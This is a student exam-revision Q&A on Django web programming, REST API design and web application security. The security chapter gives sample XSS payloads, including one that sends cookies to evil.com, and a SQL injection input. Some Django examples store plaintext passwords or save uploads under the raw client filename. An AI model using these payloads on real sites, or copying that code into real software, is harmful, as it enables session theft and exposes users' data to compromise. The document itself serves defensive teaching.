# Web Application Programming — Q&A Revision
### Chapters 3, 4, 5 & 6 | Model Exam Questions & Answers

---

# Chapter 3 — Server-Side Web Programming

---

### Q: Explain MVC Architecture with neat diagram. [8]

**Answer:**

**MVC (Model–View–Controller)** is a software design pattern that separates an application into three interconnected components, making code organized, maintainable, and scalable.

**Model:**
- Represents the data layer and business logic
- Interacts directly with the database
- Performs CRUD (Create, Read, Update, Delete) operations
- Example: A `Student` class that maps to a `students` database table

**View:**
- Responsible for presentation — what the user sees
- Renders data received from the Controller
- No direct database access or business logic
- In server-rendered apps: HTML templates (Jinja2, EJS)
- In modern SPAs: React/Vue/Angular components

**Controller:**
- Acts as the middleman between Model and View
- Receives HTTP requests from the user
- Calls Model to fetch/manipulate data
- Passes data to View for rendering
- Returns the final response (HTML or JSON)

**MVC Flow:**
```
User (Browser)
    │ sends HTTP request
    ▼
Controller
    │ asks for data
    ▼
Model ←→ Database
    │ returns data
    ▼
Controller
    │ passes data
    ▼
View (Template)
    │ renders HTML
    ▼
User (Browser) sees the page
```

**Example in Django (MTV):**
```python
# Model (models.py)
class Product(models.Model):
    name = models.CharField(max_length=100)
    price = models.FloatField()

# View/Controller (views.py)
def product_list(request):
    products = Product.objects.all()          # Ask Model for data
    return render(request, 'list.html', {'products': products})  # Pass to View

# Template/View (list.html)
{% for product in products %}
    <p>{{ product.name }} - Rs. {{ product.price }}</p>
{% endfor %}
```

---

### Q: Explain MTV Architecture with neat diagram. [8]

**Answer:**

Django uses **MTV (Model–Template–View)** which is a variation of MVC:

| MTV Component | Equivalent | Role |
|---------------|-----------|------|
| Model | Model | Database structure & data logic |
| Template | View | UI rendering (HTML) |
| View | Controller | Business logic & request handling |

**Flow:**
```
Browser → URL Dispatcher (urls.py)
                    ↓
               View (views.py)
              ↙          ↘
    Model (DB)       Template (.html)
              ↘          ↙
           View assembles data
                    ↓
              HTTP Response → Browser
```

**Code Example:**
```python
# Model
class Student(models.Model):
    name = models.CharField(max_length=100)

# View (like a Controller)
def student_list(request):
    students = Student.objects.all()
    return render(request, 'students.html', {'students': students})

# Template (like a View)
# students.html
{% for s in students %}<p>{{ s.name }}</p>{% endfor %}
```

---

### Q: Explain how to set, get and delete sessions. [4]

**Answer:**

A session is a server-side storage mechanism that maintains user state across multiple HTTP requests.

```python
# SETTING a session
def login_view(request):
    if request.method == 'POST':
        user = authenticate(request, username=request.POST['username'],
                          password=request.POST['password'])
        if user:
            login(request, user)
            request.session['user_id'] = user.id        # Set session key
            request.session['username'] = user.username
            request.session.set_expiry(3600)             # 1 hour expiry
            return redirect('/dashboard/')

# GETTING a session value
def dashboard(request):
    username = request.session.get('username', 'Guest')  # Get with default
    user_id = request.session.get('user_id')
    return render(request, 'dashboard.html', {'username': username})

# DELETING a session
def logout_view(request):
    # Delete specific key
    if 'username' in request.session:
        del request.session['username']

    # OR delete entire session
    request.session.flush()
    logout(request)
    return redirect('/login/')
```

---

### Q: Explain how to set, get and delete cookies from server side. [4]

**Answer:**

```python
# SETTING a cookie
def set_cookie(request):
    response = HttpResponse("Cookie Set!")
    response.set_cookie(
        key='username',
        value='sunil',
        max_age=3600,        # Seconds (1 hour)
        httponly=True,       # Prevents JS access
        secure=True,         # HTTPS only
        samesite='Lax'       # CSRF protection
    )
    return response

# GETTING a cookie
def get_cookie(request):
    username = request.COOKIES.get('username', 'Guest')
    return HttpResponse(f"Hello {username}")

# DELETING a cookie
def delete_cookie(request):
    response = HttpResponse("Cookie Deleted!")
    response.delete_cookie('username')
    return response
```

---

### Q: What is Django? Explain file structure of Django Project and Django App. [1+4]

**Answer:**

**Django** is a high-level Python web framework that enables rapid development of secure, scalable web applications. It follows the MVT (Model–View–Template) pattern and is known as a "batteries-included" framework because it comes with built-in tools for authentication, ORM, admin panel, form handling, and security.

**Django Project Structure:**
```
myproject/
├── manage.py              # CLI utility (runserver, makemigrations, migrate)
├── myproject/
│   ├── __init__.py        # Makes it a Python package
│   ├── settings.py        # All project configurations (DB, apps, middleware)
│   ├── urls.py            # Root URL routing
│   ├── wsgi.py            # For deployment (synchronous)
│   └── asgi.py            # For async deployment
└── myapp/
    ├── __init__.py
    ├── admin.py           # Register models for admin panel
    ├── apps.py            # App configuration
    ├── models.py          # Database models (classes → tables)
    ├── views.py           # Request handling logic
    ├── urls.py            # URL patterns for this app
    ├── forms.py           # Django form classes
    ├── tests.py           # Unit tests
    ├── serializers.py     # For DRF (API serialization)
    └── migrations/        # Auto-generated migration files
        └── 0001_initial.py
    templates/             # HTML templates
    static/                # CSS, JS, images
```

---

### Q: What is Routing? How do you handle routing in server side? Give examples. [1+4]

**Answer:**

**Routing** is the process of mapping incoming URL requests to specific view functions or controllers that handle those requests.

In Django, routing is managed through the `urls.py` file using URL patterns:

```python
# myproject/urls.py
from django.contrib import admin
from django.urls import path, include

urlpatterns = [
    path('admin/', admin.site.urls),
    path('', include('home.urls')),
    path('students/', include('students.urls')),
    path('api/', include('api.urls')),
]

# students/urls.py
from django.urls import path
from . import views

urlpatterns = [
    path('', views.student_list, name='student-list'),        # /students/
    path('<int:id>/', views.student_detail, name='detail'),   # /students/5/
    path('create/', views.create_student),                    # /students/create/
    path('<int:id>/edit/', views.edit_student),               # /students/5/edit/
    path('<int:id>/delete/', views.delete_student),           # /students/5/delete/
]

# views.py
def student_list(request):
    students = Student.objects.all()
    return render(request, 'students/list.html', {'students': students})

def student_detail(request, id):
    student = get_object_or_404(Student, id=id)
    return render(request, 'students/detail.html', {'student': student})
```

---

### Q: What is Templating? How do you generate dynamic HTML content in server side? [1+4]

**Answer:**

**Templating** is the process of generating dynamic HTML pages by embedding data and logic inside HTML templates. Django uses the **Django Template Language (DTL)**.

```python
# views.py — pass data to template
def home(request):
    context = {
        'title': 'Student Portal',
        'students': Student.objects.all(),
        'count': Student.objects.count(),
    }
    return render(request, 'home.html', context)
```

```html
<!-- home.html — dynamic HTML -->
<!DOCTYPE html>
<html>
<head><title>{{ title }}</title></head>
<body>
    <h1>Total Students: {{ count }}</h1>

    {% if students %}
        <table>
        {% for student in students %}
            <tr>
                <td>{{ forloop.counter }}</td>
                <td>{{ student.name }}</td>
                <td>{{ student.email }}</td>
            </tr>
        {% endfor %}
        </table>
    {% else %}
        <p>No students enrolled yet.</p>
    {% endif %}
</body>
</html>
```

---

### Q: What are static files? What is ORM? What are benefits of ORM? [2+2+2]

**Answer:**

**Static Files:** Files that are served as-is to the browser without any processing — CSS stylesheets, JavaScript files, images, fonts. In Django:
```python
# settings.py
STATIC_URL = '/static/'
STATICFILES_DIRS = [BASE_DIR / 'static']

# In template
{% load static %}
<link href="{% static 'css/style.css' %}" rel="stylesheet">
```

**ORM (Object Relational Mapping):** A programming technique that maps database tables to Python classes (or objects), allowing developers to interact with the database using Python code instead of raw SQL.

```
Python Class  ←→  Database Table
Object        ←→  Row
Attribute     ←→  Column
```

**Benefits of ORM:**
1. **No Raw SQL** — use Python syntax instead
2. **Database Independence** — switch MySQL to PostgreSQL without rewriting code
3. **Security** — prevents SQL injection automatically
4. **Readability** — cleaner, more maintainable code
5. **Productivity** — faster development with less boilerplate

---

### Q: What is middleware? Create custom middleware for logging. [2+4]

**Answer:**

**Middleware** is a component that sits between the request and response cycle. It processes every request before it reaches the view and every response before it is sent to the client. It works **globally** for all requests.

Uses of middleware: Authentication checks, CSRF protection, Logging, Session handling, Security headers, Rate limiting.

**Custom Logging Middleware:**

```python
# middleware/logging.py
import logging
import time

logger = logging.getLogger(__name__)

class RequestLoggingMiddleware:
    """Logs every request and response with timestamp and duration."""

    def __init__(self, get_response):
        self.get_response = get_response    # Next middleware or view

    def __call__(self, request):
        # ---- BEFORE VIEW ----
        start = time.time()
        logger.info(
            f"[{start}] REQUEST: {request.method} {request.path} "
            f"| IP: {request.META.get('REMOTE_ADDR', 'unknown')} "
            f"| User: {getattr(request, 'user', 'anonymous')}"
        )

        # Call next middleware or view
        response = self.get_response(request)

        # ---- AFTER VIEW ----
        duration = round((time.time() - start) * 1000, 2)
        logger.info(
            f"RESPONSE: {response.status_code} "
            f"| Path: {request.path} "
            f"| Duration: {duration}ms"
        )

        return response

# Register in settings.py
# MIDDLEWARE = [..., 'myapp.middleware.logging.RequestLoggingMiddleware']
```

---

### Q: Explain with example syntax of Django Template Language. [6]

**Answer:**

Django Template Language (DTL) allows embedding Python-like logic inside HTML templates.

```html
<!DOCTYPE html>
<html>
<head>
    <title>{% block title %}Default Title{% endblock %}</title>
    {% load static %}
    <link rel="stylesheet" href="{% static 'css/style.css' %}">
</head>
<body>

<!-- 1. VARIABLES: {{ variable }} -->
<h1>Welcome, {{ username }}!</h1>
<p>Your GPA: {{ student.gpa|floatformat:2 }}</p>

<!-- 2. FILTERS: {{ value|filter }} -->
<p>{{ name|upper }}</p>           <!-- SUNIL -->
<p>{{ bio|truncatewords:20 }}</p>  <!-- First 20 words... -->
<p>{{ date|date:"F j, Y" }}</p>   <!-- March 18, 2026 -->

<!-- 3. IF STATEMENTS: {% if %} -->
{% if student.gpa >= 3.5 %}
    <p class="honor">Honor Student</p>
{% elif student.gpa >= 2.5 %}
    <p>Average Student</p>
{% else %}
    <p>Needs Improvement</p>
{% endif %}

<!-- 4. FOR LOOPS: {% for %} -->
<ul>
{% for course in courses %}
    <li>{{ forloop.counter }}. {{ course.title }}</li>
{% empty %}
    <li>No courses enrolled.</li>
{% endfor %}
</ul>

<!-- 5. URL TAG: {% url %} -->
<a href="{% url 'student-list' %}">All Students</a>
<a href="{% url 'student-detail' id=student.id %}">View</a>

<!-- 6. TEMPLATE INHERITANCE -->
{% extends 'base.html' %}
{% block content %}
    <!-- page-specific content -->
{% endblock %}

<!-- 7. INCLUDE PARTIAL -->
{% include 'partials/navbar.html' %}

<!-- 8. CSRF TOKEN for forms -->
<form method="POST">
    {% csrf_token %}
    <!-- form fields -->
</form>

<!-- 9. COMMENTS -->
{# This is a comment, not visible in output #}

</body>
</html>
```

---

### Q: What are different field types for defining models in Django? Give example. [6]

**Answer:**

```python
from django.db import models

class Patient(models.Model):
    # Text Fields
    name = models.CharField(max_length=100)          # Short text (required max_length)
    address = models.TextField()                      # Long text, unlimited
    slug = models.SlugField(unique=True)              # URL-friendly: "john-doe-123"

    # Numeric Fields
    age = models.IntegerField()                       # Integer
    weight = models.FloatField()                      # Floating point
    fee = models.DecimalField(max_digits=10, decimal_places=2)  # Precise decimal

    # Boolean
    is_admitted = models.BooleanField(default=False)

    # Date/Time
    dob = models.DateField()                          # Date only: 2000-03-18
    admitted_at = models.DateTimeField(auto_now_add=True)  # Auto on creation
    updated_at = models.DateTimeField(auto_now=True)       # Auto on each save

    # Contact
    email = models.EmailField(unique=True)
    mobile = models.CharField(max_length=15)
    website = models.URLField(blank=True)

    # Files
    photo = models.ImageField(upload_to='photos/')    # Image upload
    report = models.FileField(upload_to='reports/')   # Any file upload

    # Relationships
    doctor = models.ForeignKey('Doctor', on_delete=models.CASCADE)  # Many-to-one

    # Other
    gender = models.CharField(max_length=10, choices=[('M', 'Male'), ('F', 'Female')])

    def __str__(self):
        return self.name
```

---

### Q: What is Database Migration? What are the major differences between Sessions and Cookies? [2+4]

**Answer:**

**Database Migration:** The process of propagating changes made to Django models (Python classes) to the actual database schema. When you add/modify/delete a model field, you need to create and apply migrations.

```bash
python manage.py makemigrations   # Detects model changes, creates migration file
python manage.py migrate          # Applies migration to database
python manage.py showmigrations   # Shows all migration status
```

**Sessions vs Cookies:**

| Feature | Sessions | Cookies |
|---------|----------|---------|
| Storage Location | Server-side (DB/memory) | Client-side (browser) |
| Security | More secure (data not exposed) | Less secure (stored in browser) |
| Data Size | Can store large data | Max ~4KB per cookie |
| Access | Only accessible server-side | Accessible by JS (unless HttpOnly) |
| Expiry | Server controls expiry | Set via max_age/expires |
| Performance | Requires DB lookup | No server lookup needed |
| Use Case | Login state, sensitive data | Preferences, tracking, tokens |
| Dependency | Needs a session ID cookie | Independent |

---

### Q: Compare Django, Flask, FastAPI, ASP.NET, Spring Boot, and Node.js. [4]

**Answer:**

| Feature | Django | Flask | FastAPI | ASP.NET | Spring Boot | Node.js |
|---------|--------|-------|---------|---------|-------------|---------|
| Language | Python | Python | Python | C# | Java | JavaScript |
| Type | Full-stack | Micro | Modern API | Enterprise | Enterprise | Runtime |
| ORM Built-in | Yes | No | No | Yes | Yes | No |
| Performance | Medium | Medium | Very High | High | Very High | High |
| Async | Via ASGI | Partial | Native | Yes | Yes | Native |
| Admin Panel | Yes | No | Auto Swagger | Yes | No | No |
| Learning Curve | Medium | Easy | Easy | Hard | Hard | Easy |
| Best For | Full apps, CMS | Microservices | APIs | Enterprise | Enterprise | Real-time |

---

### Q: Write a controller (view) that checks login credentials [7]

**Answer:**

```python
# models.py
from django.db import models

class Student(models.Model):
    username = models.CharField(max_length=50, unique=True)
    password = models.CharField(max_length=100)
    name = models.CharField(max_length=100)

# views.py
from django.shortcuts import render, redirect
from django.contrib import messages
from .models import Student

def login_view(request):
    if request.method == 'POST':
        username = request.POST.get('username', '').strip()
        password = request.POST.get('password', '').strip()

        # Validate inputs
        if not username or not password:
            messages.error(request, 'Username and password are required')
            return render(request, 'login.html')

        # Check credentials against Student table
        try:
            student = Student.objects.get(username=username, password=password)
            # Credentials match - set session and redirect
            request.session['student_id'] = student.id
            request.session['student_name'] = student.name
            return redirect('/dashboard/')
        except Student.DoesNotExist:
            # Credentials don't match
            messages.error(request, 'Invalid username/password')
            return render(request, 'login.html')

    return render(request, 'login.html')

def dashboard(request):
    if not request.session.get('student_id'):
        return redirect('/login/')
    name = request.session.get('student_name', 'Student')
    return render(request, 'dashboard.html', {'name': name})
```

```html
<!-- login.html -->
<form method="POST" action="/login/">
    {% csrf_token %}
    <input type="text" name="username" placeholder="Username" required>
    <input type="password" name="password" placeholder="Password" required>
    <button type="submit">Login</button>
    {% if messages %}
        {% for message in messages %}
            <p style="color:red;">{{ message }}</p>
        {% endfor %}
    {% endif %}
</form>
```

---

### Q: Write server side code to upload a file and validate file extension and size. [6]

**Answer:**

```python
# views.py
from django.shortcuts import render
from django.http import HttpResponse
import os

def upload_file(request):
    if request.method == 'POST':
        uploaded_file = request.FILES.get('file')

        if not uploaded_file:
            return render(request, 'upload.html', {'error': 'No file uploaded'})

        # 1. Validate file extension
        allowed_extensions = ['jpg', 'jpeg', 'png', 'gif']
        file_name = uploaded_file.name
        file_ext = file_name.rsplit('.', 1)[-1].lower() if '.' in file_name else ''

        if file_ext not in allowed_extensions:
            return render(request, 'upload.html', {
                'error': f'Invalid file type. Allowed: {", ".join(allowed_extensions)}'
            })

        # 2. Validate file size (max 2MB = 2 * 1024 * 1024 bytes)
        max_size = 2 * 1024 * 1024
        if uploaded_file.size > max_size:
            return render(request, 'upload.html', {'error': 'File size must be less than 2MB'})

        # Save the file
        save_path = os.path.join('media/uploads', file_name)
        with open(save_path, 'wb+') as destination:
            for chunk in uploaded_file.chunks():
                destination.write(chunk)

        return render(request, 'upload.html', {'success': 'File uploaded successfully!'})

    return render(request, 'upload.html')
```

```html
<!-- upload.html -->
<form method="POST" enctype="multipart/form-data">
    {% csrf_token %}
    <input type="file" name="file" accept=".jpg,.jpeg,.png,.gif">
    <button type="submit">Upload</button>
    {% if error %}<p style="color:red;">{{ error }}</p>{% endif %}
    {% if success %}<p style="color:green;">{{ success }}</p>{% endif %}
</form>
```

---

---

# Chapter 4 — Web Services and APIs

---

**Q1. What is an API? List its roles in web development. [2071, 2072, 2074]**

**Answer:**

An **API (Application Programming Interface)** is a set of rules and protocols that enables different software applications to communicate with each other. It defines how requests and responses are structured.

**Roles of APIs in web development:**
1. **Frontend-Backend Communication:** Connect React/Angular frontend to Django/Node backend
2. **Third-party Integration:** Payment gateways (eSewa, Stripe), maps, social login
3. **Mobile app backend:** Mobile apps consume same REST APIs as web
4. **Microservices communication:** Internal service-to-service communication
5. **Public data access:** Weather, currency, government data
6. **Business logic exposure:** Share capabilities with partners via APIs

---

**Q2. List and explain the six constraints of REST architecture. [2073, 2075, 2076, 2078]**

**Answer:**

The six REST constraints defined by Roy Fielding are:

1. **Client-Server:** Separation of UI (client) and data storage (server). Enables independent evolution of both.

2. **Stateless:** Each request must be self-contained. The server stores no client session state between requests. Authentication info (JWT token) must be sent with every request.

3. **Cacheable:** Responses must declare whether they are cacheable. Caching reduces server load and improves performance.

4. **Uniform Interface:** A consistent way to interact with the server — use standard HTTP methods, resource URIs, and self-descriptive messages. Includes HATEOAS (links to related resources in responses).

5. **Layered System:** Client cannot tell whether it is connected directly to the server or through intermediaries (load balancer, cache, API gateway). Improves scalability and security.

6. **Code on Demand (Optional):** Servers may extend client functionality by sending executable code (JavaScript). The only optional constraint.

---

**Q3. Differentiate between JSON and XML with examples. [2072, 2074, 2077]**

**Answer:**

| Feature | JSON | XML |
|---------|------|-----|
| Verbosity | Compact | Verbose |
| Data types | Native (number, boolean, null, array) | Everything is text |
| Comments | Not supported | Supported |
| Parsing speed | Fast | Slower |
| File size | Smaller | Larger (~2x) |
| Use case | REST APIs, modern web | SOAP, enterprise, legacy |

**JSON Example:**
```json
{"user": {"name": "Ram", "age": 22, "active": true}}
```

**XML Example:**
```xml
<user><name>Ram</name><age>22</age><active>true</active></user>
```

JSON is preferred for modern REST APIs due to its simplicity, native JavaScript support, and smaller payload size.

---

**Q4. What is serialization and deserialization? Explain with a Django REST Framework example. [2075, 2079]**

**Answer:**

**Serialization** is converting a Python object (Django model instance or queryset) into a transmittable format (JSON/XML) for API responses.

**Deserialization** is the reverse — converting incoming JSON data (from HTTP request body) into a Python object that can be validated and saved to the database.

**DRF Example:**
```python
from rest_framework import serializers
from .models import Product

class ProductSerializer(serializers.ModelSerializer):
    class Meta:
        model = Product
        fields = ['id', 'name', 'price']

# Serialization (Python → JSON):
product = Product.objects.get(id=1)
serializer = ProductSerializer(product)
print(serializer.data)  # {'id': 1, 'name': 'Laptop', 'price': '75000.00'}

# Deserialization (JSON → Python):
data = {'name': 'New Laptop', 'price': '80000.00'}
serializer = ProductSerializer(data=data)
if serializer.is_valid():
    serializer.save()  # Creates new Product in database
```

---

**Q5. What are microservices? Compare with monolithic architecture. [2076, 2078, 2080]**

**Answer:**

**Microservices** is an architectural style where an application is built as a collection of small, independent services, each responsible for a specific business function, communicating via APIs.

**Comparison:**

| Aspect | Monolithic | Microservices |
|--------|-----------|---------------|
| Deployment | Single unit | Independent services |
| Scaling | Scale entire app | Scale individual services |
| Technology | Single tech stack | Polyglot (each service can differ) |
| Failure | One crash affects all | Fault isolation |
| Complexity | Simpler initially | Complex distributed system |
| Team size | Small teams work well | Scales with large teams |
| Database | Shared database | Each service has own DB |

**When to use Microservices:** Large, complex applications with multiple teams and high scalability needs (Netflix, Amazon).
**When to use Monolithic:** Startups, small teams, simple applications in early stages.

---

**Q6. Design a RESTful API for a library management system. Show endpoints, HTTP methods, status codes, and sample request/response. [2073, 2077, 2079]**

**Answer:**

**Library Management REST API Design:**

**Base URL:** `https://library.ncoe.edu.np/api/v1/`

**Resources and Endpoints:**

```
Books:
GET    /books                  → List all books
POST   /books                  → Add new book (librarian only)
GET    /books/{id}             → Get book details
PUT    /books/{id}             → Update book (librarian only)
DELETE /books/{id}             → Delete book (admin only)
GET    /books?search=python&available=true  → Search with filters

Members:
GET    /members                → List members
POST   /members                → Register new member
GET    /members/{id}           → Get member info
PUT    /members/{id}           → Update member

Borrowings:
POST   /borrowings             → Borrow a book
GET    /borrowings?member_id=5 → Member's borrowing history
PATCH  /borrowings/{id}/return → Return a book
GET    /borrowings/overdue     → List overdue books
```

**Sample: Borrow a Book**

```http
POST /api/v1/borrowings/
Authorization: Bearer <member_token>
Content-Type: application/json

{
  "book_id": 42,
  "member_id": 7
}
```

**Success Response (201 Created):**
```json
{
  "id": 156,
  "book": {"id": 42, "title": "Clean Code", "isbn": "978-0132350884"},
  "member": {"id": 7, "name": "Sita Rai"},
  "borrowed_date": "2026-03-18",
  "due_date": "2026-04-01",
  "status": "borrowed"
}
```

**Error Responses:**
```json
// 404 - Book not found
{"error": {"code": "NOT_FOUND", "message": "Book with id 42 not found"}}

// 409 - Book already borrowed
{"error": {"code": "CONFLICT", "message": "This book is currently not available"}}

// 422 - Validation error
{"error": {"code": "VALIDATION_ERROR", "message": "member_id is required"}}
```

**HTTP Status Codes used:**
- `200 OK` — successful GET
- `201 Created` — successful borrow/create
- `204 No Content` — successful delete
- `400 Bad Request` — malformed request
- `401 Unauthorized` — not logged in
- `403 Forbidden` — insufficient permissions
- `404 Not Found` — book/member doesn't exist
- `409 Conflict` — book already borrowed
- `422 Unprocessable Entity` — validation failed

---

**Q7. Explain microservices architecture in detail including advantages, challenges, and communication patterns. [2078, 2080]**

**Answer:**

**Microservices Architecture** decomposes a monolithic application into small, loosely coupled services.

**Core Characteristics:**
- Each service handles one business capability
- Independent deployment and scaling
- Own database per service (polyglot persistence)
- Communicate via REST APIs or message queues
- Built and maintained by small, autonomous teams

**Architecture Diagram:**
```
Client (Browser/Mobile App)
            ↓
      [API Gateway]
      /     |      \
User     Product    Order
Service  Service    Service
  |         |          |
User DB  Product DB  Order DB
                        |
              [Message Queue (RabbitMQ)]
                   /          \
            Payment         Notification
            Service          Service
```

**Advantages:**
1. Each service can be scaled independently
2. Fault in one service doesn't crash the system
3. Different teams can use different technologies
4. Faster, independent deployments
5. Easier to understand individual services
6. Better alignment with business domains

**Challenges:**
1. Distributed system complexity (network failures, latency)
2. Data consistency across services (no distributed transactions)
3. Service discovery — how services find each other
4. Increased operational overhead (Docker, Kubernetes, monitoring)
5. Debugging distributed requests (need distributed tracing with Jaeger/Zipkin)
6. Testing complexity (need service stubs/mocks)

**Communication Patterns:**
- **Synchronous:** REST API calls between services (immediate response needed)
- **Asynchronous:** Message queues (RabbitMQ, Kafka) — order placed → notification service sends email
- **Event-driven:** Services publish/subscribe to events

---

**Q8. What is data validation? How does Django REST Framework implement validation? Provide examples of field-level and object-level validation. [2074, 2079]**

**Answer:**

**Data Validation** is the process of verifying that incoming data meets expected constraints before it is processed or stored. It ensures data integrity, security, and business rule compliance.

**Why Validation is Important:**
- Prevents invalid data from entering the database
- Protects against injection attacks
- Provides meaningful error messages to clients
- Enforces business rules

**DRF Validation Levels:**

**1. Field-Level Validation** (per-field, using `validate_<fieldname>` method):
```python
class UserSerializer(serializers.ModelSerializer):
    class Meta:
        model = User
        fields = ['username', 'email', 'age', 'phone']

    def validate_age(self, value):
        if value < 18:
            raise serializers.ValidationError("Must be at least 18 years old.")
        if value > 120:
            raise serializers.ValidationError("Invalid age.")
        return value

    def validate_phone(self, value):
        if not value.startswith(('98', '97')):
            raise serializers.ValidationError("Must be a valid Nepali phone number.")
        if len(value) != 10:
            raise serializers.ValidationError("Phone must be 10 digits.")
        return value
```

**2. Object-Level Validation** (cross-field validation, using `validate` method):
```python
class EventSerializer(serializers.ModelSerializer):
    class Meta:
        model = Event
        fields = ['title', 'start_date', 'end_date', 'ticket_price', 'event_type']

    def validate(self, data):
        # Cross-field: end must be after start
        if data['end_date'] <= data['start_date']:
            raise serializers.ValidationError(
                "End date must be after start date."
            )
        # Business rule: premium events must cost at least 500
        if data['event_type'] == 'premium' and data['ticket_price'] < 500:
            raise serializers.ValidationError(
                "Premium events must have ticket price of at least Rs. 500."
            )
        return data
```

**3. Built-in DRF Validators:**
```python
from rest_framework.validators import UniqueValidator
from django.core.validators import MinValueValidator

class ProductSerializer(serializers.ModelSerializer):
    name = serializers.CharField(
        validators=[UniqueValidator(queryset=Product.objects.all())]
    )
    price = serializers.DecimalField(
        max_digits=10,
        decimal_places=2,
        validators=[MinValueValidator(0.01)]
    )
```

**Validation Error Response:**
```json
{
  "age": ["Must be at least 18 years old."],
  "phone": ["Phone must be 10 digits."],
  "non_field_errors": ["End date must be after start date."]
}
```

---

**Q9. Compare REST and SOAP web services. What makes REST the preferred choice for modern web APIs? [2071, 2073]**

**Answer:**

| Feature | REST | SOAP |
|---------|------|------|
| Protocol | HTTP | HTTP, SMTP, TCP (any) |
| Data format | JSON, XML | XML only |
| Complexity | Simple | Complex (WSDL, envelope) |
| Performance | Faster, lightweight | Slower (XML overhead) |
| State | Stateless | Can be stateful |
| Security | HTTPS, JWT, OAuth | WS-Security (built-in) |
| Caching | Supports HTTP caching | Difficult to cache |
| Error handling | HTTP status codes | SOAP Fault element |
| Standards | Architectural style | Strict standard (W3C) |
| Use case | Modern web/mobile APIs | Enterprise, banking, legacy |

**Why REST is preferred for modern APIs:**

1. **Simplicity:** Uses familiar HTTP methods; no complex XML envelopes or WSDL contracts required
2. **JSON support:** Lighter payload than SOAP's mandatory XML; faster parsing in browsers
3. **HTTP caching:** GET responses can be cached naturally; SOAP has no native caching
4. **Statelessness:** Each request is independent; better for horizontal scaling
5. **Mobile-friendly:** Lower bandwidth consumption; critical for mobile apps
6. **Developer experience:** Easy to test with curl/Postman; widely understood

SOAP remains relevant in enterprise/financial systems where strict contracts, ACID compliance, and built-in WS-Security are required.

---

**Q10. What is API versioning? Why is it needed, and what are the different versioning strategies? [2076, 2080]**

**Answer:**

**API Versioning** is the practice of managing changes to an API over time while maintaining backward compatibility for existing clients.

**Why Versioning is Needed:**
- APIs evolve — new features added, old ones deprecated
- Breaking changes (removing fields, changing data types) would break existing clients
- Different clients may need different versions (mobile app v1 vs web app v2)
- Allows gradual migration to new API versions

**Versioning Strategies:**

**1. URL Path Versioning (Most Common):**
```
GET /api/v1/products/
GET /api/v2/products/   ← v2 may return additional fields
```
*Pros:* Explicit, easy to test, visible in browser
*Cons:* URL proliferation with many versions

**2. Query Parameter Versioning:**
```
GET /api/products?version=1
GET /api/products?v=2
```
*Pros:* Clean URLs, easy to implement
*Cons:* Can be overlooked, not RESTful

**3. Request Header Versioning:**
```http
GET /api/products/
Accept: application/vnd.myapp.v2+json
```
*Pros:* Clean URLs, follows HTTP spec
*Cons:* Harder to test in browser

**4. Subdomain Versioning:**
```
https://v1.api.example.com/products/
https://v2.api.example.com/products/
```
*Pros:* Clear separation
*Cons:* DNS configuration required, more complex

**Best Practices:**
- Version from day one (even v1)
- Never break existing versions without notice
- Provide deprecation timeline (e.g., v1 deprecated in 6 months)
- Document changes between versions
- URL path versioning is generally recommended for clarity

---

---

# Chapter 5 — Web Application Security

---

**Q1. Explain the CIA triad with examples. [2072, 2074, 2077]**

**Answer:**

The **CIA Triad** is the fundamental model of information security consisting of three core principles:

**1. Confidentiality:** Only authorized users can access information.
- Example: Only the account holder can view their bank balance
- Controls: Encryption, access control, password hashing

**2. Integrity:** Data is accurate and has not been tampered with.
- Example: A bank transfer amount cannot be modified after submission
- Controls: Input validation, digital signatures, audit logs, CSRF tokens

**3. Availability:** Authorized users can access the system when needed.
- Example: A hospital's patient records system must be available 24/7
- Controls: DDoS protection, load balancing, backups, rate limiting

All three must be maintained simultaneously for a secure system.

---

**Q2. What are the three types of XSS? Explain with examples. [2073, 2075, 2078]**

**Answer:**

**1. Stored XSS (Persistent):**
Malicious script is saved to the database and executed for all users who view the page.
```html
Comment field: Great article! <script>document.location='http://evil.com?c='+document.cookie</script>
```
All users who view the page have their cookies stolen.

**2. Reflected XSS (Non-Persistent):**
Malicious script is in the URL, reflected back in the server's response.
```
https://example.com/search?q=<script>alert(document.cookie)</script>
```
Attacker sends this crafted URL to victims. The script runs when they click it.

**3. DOM-Based XSS:**
Vulnerability in client-side JavaScript that inserts URL data directly into the DOM.
```javascript
document.getElementById('output').innerHTML = location.hash.substring(1);
// URL: https://example.com/#<img src=x onerror=stealCookies()>
```
The server is not involved — purely client-side vulnerability.

---

**Q3. List and explain at least 5 methods to prevent XSS attacks. [2074, 2076, 2079]**

**Answer:**

1. **Output Encoding:** Convert `<`, `>`, `&`, `"`, `'` to HTML entities before rendering user input in HTML. Prevents browser from interpreting user input as code.

2. **Content Security Policy (CSP):** HTTP header that restricts which sources can execute scripts (`Content-Security-Policy: script-src 'self'`). Blocks inline scripts and external untrusted scripts.

3. **HttpOnly Cookie Flag:** Marks cookies as inaccessible to JavaScript (`document.cookie`). Even if XSS injection succeeds, session cookies cannot be stolen.

4. **Input Validation:** Validate and reject unexpected characters on the server side before processing.

5. **Use `textContent` Instead of `innerHTML`:** In JavaScript, never insert user data with `innerHTML` (which interprets HTML). Use `textContent` which treats input as plain text.

6. **Template Auto-Escaping:** Use template engines (Django, Jinja2) with auto-escaping enabled so user data is always HTML-encoded before rendering.

7. **Input Sanitization with Allowlist:** For rich text, use libraries like `bleach` to only allow known-safe HTML tags.

---

**Q4. Explain SQL Injection. What are its types and how can it be prevented? [2071, 2073, 2075, 2077, 2080]**

**Answer:**

**SQL Injection** is an attack where malicious SQL code is inserted into input fields that are directly concatenated into database queries, allowing attackers to manipulate the query.

**Example:**
```python
# Vulnerable code
query = "SELECT * FROM users WHERE username='" + username + "'"
# Input: ' OR '1'='1
# Resulting query: SELECT * FROM users WHERE username='' OR '1'='1'
# Returns all users!
```

**Types of SQL Injection:**

1. **In-Band SQLi:** Attacker uses the same channel for both attack and result extraction.
   - **Error-Based:** Extract info from database error messages
   - **UNION-Based:** Use UNION to retrieve data from other tables

2. **Blind SQLi:** Application doesn't return data directly; attacker infers from behavior.
   - **Boolean-Based:** True/false questions about the database
   - **Time-Based:** Use SLEEP() to determine true/false conditions

3. **Out-of-Band SQLi:** Receive data via separate channel (DNS, HTTP from DB server). Rare, requires specific DB features.

**Prevention Methods:**
1. **Parameterized queries** — pass inputs as parameters, never concatenate
2. **Use ORM** — Django ORM generates parameterized queries automatically
3. **Input validation** — whitelist allowed characters/values
4. **Principle of least privilege** — database user should only have necessary permissions
5. **Disable detailed error messages** — don't show DB errors to users in production
6. **WAF** — Web Application Firewall to filter malicious requests
7. **Stored procedures** — predefined queries that can't be modified
